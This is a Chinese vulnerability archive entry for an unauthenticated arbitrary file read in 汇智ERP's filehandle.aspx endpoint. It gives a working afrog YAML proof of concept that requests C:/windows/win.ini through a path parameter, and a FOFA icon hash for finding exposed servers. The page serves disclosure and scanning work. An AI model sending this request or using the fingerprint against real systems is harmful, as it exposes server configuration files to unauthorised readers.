---
title: 'huizhi-erp-filehandle-fileread: 汇智ERP接口filehandle.aspx存在任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 汇智ERP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huizhi-erp-filehandle-fileread.yaml
biupoc_url: https://poc.biu.life/ti/qC2zUAUJlVxpas_CmRW9pEF2Qqo0ZVYMmE1-xz2gm-6pWR-HucZGGZ07da1pujhEAJGbIFcVf2UDZkV7E_O7M0Njz-u8b4zicyHX54AqHrbwCBQS51hNMRXYUXR-eShhHdYxJCG9ngiaDtga9A
references:
- https://www.cnblogs.com/0neOr2eR0/p/18711125
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B1%87%E6%99%BAERP/%E6%B1%87%E6%99%BAERP%E6%8E%A5%E5%8F%A3filehandle.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/ibaiw/2024Hvv/blob/main/%E6%B1%87%E6%99%BAERP%20filehandle.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.wwlib.cn/index.php/artread/artid/11204.html
- https://github.com/wy876/POC/blob/main/%E6%B1%87%E6%99%BAERP/%E6%B1%87%E6%99%BAERP%E6%8E%A5%E5%8F%A3filehandle.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# huizhi-erp-filehandle-fileread: 汇智ERP接口filehandle.aspx存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qC2zUAUJlVxpas_CmRW9pEF2Qqo0ZVYMmE1-xz2gm-6pWR-HucZGGZ07da1pujhEAJGbIFcVf2UDZkV7E_O7M0Njz-u8b4zicyHX54AqHrbwCBQS51hNMRXYUXR-eShhHdYxJCG9ngiaDtga9A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：汇智ERP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

汇智ERP filehandle.aspx 接口处任意文件读取漏洞，未经身份验证的攻击者可以利用此漏洞读取系统内部配置文件，造成信息泄露，导致系统处于极不安全的状态。fofa: icon_hash="-642591392"

## PoC

```yaml
id: huizhi-erp-filehandle-fileread

info:
  name: 汇智ERP接口filehandle.aspx存在任意文件读取漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    汇智ERP filehandle.aspx 接口处任意文件读取漏洞，未经身份验证的攻击者可以利用此漏洞读取系统内部配置文件，造成信息泄露，导致系统处于极不安全的状态。
    fofa: icon_hash="-642591392"
  reference:
    - https://blog.csdn.net/weixin_45790890/article/details/140934674
  tags: fileread,huizhi
  created: 2025/03/26

rules:
  r0:
    request:
      method: GET
      path: /nssys/common/filehandle.aspx?filepath=C%3a%2fwindows%2fwin%2eini
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'for 16-bit app support')&&
      response.body.bcontains(b'fonts')
expression: r0()
```

独立文件：[`pocs/2025/2025_huizhi-erp-filehandle-fileread-汇智erp接口filehandle-aspx存在任意文件读取漏洞.yaml`](../../pocs/2025/2025_huizhi-erp-filehandle-fileread-汇智erp接口filehandle-aspx存在任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/huizhi-erp-filehandle-fileread.yaml
- https://www.cnblogs.com/0neOr2eR0/p/18711125
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B1%87%E6%99%BAERP/%E6%B1%87%E6%99%BAERP%E6%8E%A5%E5%8F%A3filehandle.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/ibaiw/2024Hvv/blob/main/%E6%B1%87%E6%99%BAERP%20filehandle.aspx%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://www.wwlib.cn/index.php/artread/artid/11204.html
- https://github.com/wy876/POC/blob/main/%E6%B1%87%E6%99%BAERP/%E6%B1%87%E6%99%BAERP%E6%8E%A5%E5%8F%A3filehandle.aspx%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
